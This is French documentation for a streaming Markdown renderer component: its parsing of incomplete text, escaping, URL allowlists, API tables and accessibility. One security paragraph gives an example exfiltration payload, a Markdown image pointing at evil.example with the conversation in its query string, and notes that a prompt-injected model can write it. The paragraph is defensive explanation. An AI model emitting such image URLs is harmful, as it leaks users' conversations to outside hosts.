# Markdown

Affiche un texte en Markdown, comme un modèle écrit ses réponses. Il couvre ce que les réponses d'un chat utilisent : paragraphes, titres, italique, gras et texte barré, code en ligne, blocs de code, listes ordonnées, non ordonnées et listes de tâches (imbriquées), citations, liens, images, filets, tableaux et retours à la ligne.

Il est fait pour le flux. Passez le texte sous forme d'accesseur : l'affichage suit le texte à mesure qu'il grandit. La fin du texte est lue comme si elle était fermée : `**gras` est déjà en gras, `` `code `` est déjà du code, `[un lien](htt` montre le texte du lien, et une clôture de code ouverte est un bloc de code. Un marqueur encore seul, comme `**` ou `[`, est retenu. Le lecteur ne voit donc jamais passer de syntaxe brute. Les blocs déjà écrits gardent leurs nœuds pendant que le suivant arrive : une sélection ou un bouton de copie qui s'y trouve n'est pas remis à zéro.

Le texte n'est jamais lu comme du HTML. Tout est échappé, et le HTML écrit dans le Markdown s'affiche comme du texte. Un lien garde son URL seulement pour `http:`, `https:`, `mailto:` et les URL relatives ; une image seulement pour `http:`, `https:` et les URL relatives. Toute autre URL, comme `javascript:` ou `data:`, ne laisse que le texte, sans lien. Aucun attribut `style` n'est posé : il fonctionne sous une Content-Security-Policy stricte.

Une image se charge dès qu'elle s'affiche, sans clic, et le texte est souvent la réponse d'un modèle : après une injection de prompt, un modèle peut écrire `![](https://evil.example/?q=<la conversation>)` et le navigateur l'envoie. Par défaut, toute image et tout lien en `http:` ou `https:` sont gardés, comme dans Streamdown. Quand le texte n'est pas sûr, nommez les hôtes permis avec `allowedImagePrefixes` et `allowedLinkPrefixes` (une image refusée affiche son texte alternatif, un lien refusé son texte), ou posez une CSP `img-src` sur la page. Les images sont toujours chargées avec `referrerpolicy="no-referrer"` : l'hôte de l'image n'apprend pas l'URL de la page.

Le Markdown de shadcn enveloppe Streamdown, de Vercel. nebula ne prend aucune dépendance : l'analyseur est le sien, l'apparence est celle de Streamdown.

```sh
ream nebula:add markdown
```

Molécule · `molecules/Markdown.ts` · [CodeBlock](/fr/nebula/components/code-block)

## Utilisation

<Demo name="markdown" :min-height="900" />

```ts
import { html, signal } from '@c9up/aurora'
import { Button, Markdown } from '@c9up/nebula'

const markdown = `## Premiers pas

Markdown permet d’écrire du texte mis en forme avec une syntaxe simple.

### Fonctionnalités

- Texte en **gras** et en *italique*
- [Liens](https://example.com) et \`code en ligne\`
- Listes ordonnées et non ordonnées
- Tableaux, citations et blocs de code

| Syntaxe | Résultat |
| --- | --- |
| \`**gras**\` | **gras** |
| \`*italique*\` | *italique* |
| \`\`code\`\` | \`code\` |

Et une citation ? Voyons le rendu.

> La meilleure façon d’apprendre Markdown, c’est de l’écrire. Lorem ipsum dolor sit amet consectetur adipisicing elit. Quisquam, quos.

Essayons maintenant un bloc de code. Il doit avoir des numéros de ligne et un bouton de copie.

\`\`\`tsx
export function Greeting({ name }: { name: string }) {
  return <p>Hello, {name}!</p>
}
\`\`\`

Pour la coloration syntaxique, passez une fonction \`highlight\` au composant \`Markdown\`.
`

// « Le diffuser » réécrit le texte, un mot toutes les 25 ms.
const words = markdown.split(/(?<=\s)/)
const shown = signal(words.length)
const busy = (): boolean => shown() < words.length
let timer: ReturnType<typeof setTimeout> | undefined
const tick = (): void => {
  shown(shown() + 1)
  timer = busy() ? setTimeout(tick, 25) : undefined
}
const stream = (): void => {
  clearTimeout(timer)
  shown(0)
  timer = setTimeout(tick, 25)
}

html`<div class="flex w-full max-w-md flex-col gap-4">
  ${Markdown({
    children: () => words.slice(0, shown()).join(''),
    newTabLabel: ' (s’ouvre dans un nouvel onglet)',
    copyLabel: 'Copier',
    copiedLabel: 'Copié',
  })}
  ${Button({ variant: 'outline', size: 'sm', class: 'self-start', disabled: busy, onClick: stream, children: 'Le diffuser' })}
</div>`
```

Les textes par défaut sont en anglais ; `newTabLabel`, `copyLabel` et `copiedLabel` les écrivent dans votre langue.

## Exemples

### Dans un message

Rendez la réponse de l'assistant avec Markdown, et gardez les messages de la personne en texte brut — voir [Message](/fr/nebula/components/message#une-reponse-en-markdown). La démo de [Chat](/fr/nebula/components/chat) diffuse ses réponses ainsi, et [Reasoning](/fr/nebula/components/reasoning) affiche la réflexion du modèle avec lui.

### Coloration syntaxique

Le composant ne colore rien. `highlight` reçoit chaque bloc de code et son langage, et rend un `Child` par ligne, comme les `lines` de [CodeBlock](/fr/nebula/components/code-block#les-lignes-de-votre-colorieur). Construisez les jetons en templates, jamais en texte HTML. Rendez `undefined` pour laisser un bloc brut :

```ts
import { html } from '@c9up/aurora'
import { Markdown } from '@c9up/nebula'

Markdown({
  children: answer,
  highlight: (code, language) =>
    language === 'ts' ? code.split('\n').map((line) => html`<span class="text-sky-600">${line}</span>`) : undefined,
})
```

`highlight` est rappelé à chaque changement d'un bloc encore en cours de flux : gardez-le synchrone et rapide.

### Un texte fixe

Un texte qui ne coule pas peut être une simple chaîne. Si un `**` seul à sa fin doit rester tel quel, coupez la fermeture :

```ts
Markdown({ children: 'Les notes sont marquées par **', parseIncompleteMarkdown: false })
```

### Lire l'arbre

`parseMarkdown(text)` rend les blocs, avec leur texte en ligne tel qu'il est écrit. `parseMarkdownInline(text, { incomplete })` rend le contenu en ligne d'un bloc. C'est ce que le composant affiche, pour un test ou un rendu à vous.

## API

### Markdown

| Prop | Type | Défaut | Description |
|---|---|---|---|
| `children` | `Reactive<string>` | — | Requis. Le Markdown, au fil du flux. |
| `parseIncompleteMarkdown` | `boolean` | `true` | Lit la fin du texte comme si elle était fermée, et retient un marqueur encore seul. |
| `highlight` | `(code: string, language: string) => readonly Child[] \| undefined` | — | Colore un bloc de code : un `Child` par ligne. |
| `newTabLabel` | `string` | `' (opens in a new tab)'` | Lu par les lecteurs d'écran après le texte d'un lien externe. |
| `copyLabel` | `string` | `'Copy'` | Le nom du bouton de copie. |
| `copiedLabel` | `string` | `'Copied'` | Son nom après la copie, aussi annoncé. |
| `allowedImagePrefixes` | `readonly string[]` | `['*']` | Les préfixes d'URL d'où une image peut venir, comme `'https://cdn.example.com/'`, ou `'/'` pour les URL relatives du site. Comparés sur l'URL résolue : même origine, puis segments de chemin entiers. `'*'` permet tout. |
| `allowedLinkPrefixes` | `readonly string[]` | `['*']` | Pareil, pour les liens. Les liens `mailto:` ne sont pas concernés. |
| `defaultOrigin` | `string` | — | Ce contre quoi les URL relatives et les préfixes sont résolus. |
| `class` | `Reactive<string>` | — | Fusionné en dernier. |
| `id` | `string` | — | L'`id` de la racine. |

### Ce qu'il affiche

| Markdown | Élément |
|---|---|
| Titre (`#` à `######`, ou souligné de `=` ou `-`) | `<h1>` à `<h6>` |
| Paragraphe | `<p>` |
| `**gras**`, `*italique*`, `~~barré~~` | `<strong>`, `<em>`, `<del>` |
| `` `code` `` | `<code data-slot="markdown-inline-code">` |
| Bloc de code (entre clôtures, ou en retrait de quatre espaces) | un [CodeBlock](/fr/nebula/components/code-block) aux lignes numérotées avec un bouton de copie, dans un `<div data-slot="markdown-code">` avec `data-language` |
| Liste, liste de tâches | `<ul>` / `<ol start>`, avec une case désactivée par tâche |
| `> citation` | `<blockquote>` |
| `---` | `<hr>` |
| Tableau | un `<table>` dans un `<div data-slot="markdown-table">`, les colonnes alignées par `:` |
| `[texte](url "titre")`, `<url>`, une URL nue en `https://` ou `www.` | `<a data-slot="markdown-link">` |
| `![alt](src)` | `<img>` dans un `<span data-slot="markdown-image">` |
| Deux espaces ou `\` en fin de ligne | `<br>` |

Pendant le flux, la partie encore ouverte porte `data-incomplete` : un bloc de code dont la clôture manque, un lien sans URL pour l'instant (sans `href`), une image sans source pour l'instant (un emplacement réservé).

### parseMarkdown, parseMarkdownInline

`parseMarkdown(text: string): MarkdownBlock[]`

`parseMarkdownInline(text: string, options?: { incomplete?: boolean }): MarkdownInline[]`

## Accessibilité

Le texte garde sa structure : de vrais titres, listes, citations et tableaux, que le lecteur d'écran sait parcourir. Un lien qui ouvre un nouvel onglet le dit après son texte, dans un span masqué visuellement, et reçoit `rel="noopener noreferrer"`. Un lien relatif reste dans l'onglet. Un lien encore en cours d'écriture n'a pas de `href` : ce n'est pas encore un lien, il ne prend pas le focus. La case d'une tâche est désactivée : elle montre un état, ce n'est pas une commande.

Les blocs de code sont des [CodeBlock](/fr/nebula/components/code-block#accessibilite) : le code s'atteint avec <kbd>Tab</kbd> et défile avec les flèches, et le bouton de copie annonce la copie. Tant que la clôture est ouverte, le bouton est désactivé.

Le composant n'est pas une région live. Dans un chat, la réponse se trouve dans le journal du [MessageScroller](/fr/nebula/components/message-scroller), qui signale aux lecteurs d'écran qu'elle s'écrit.
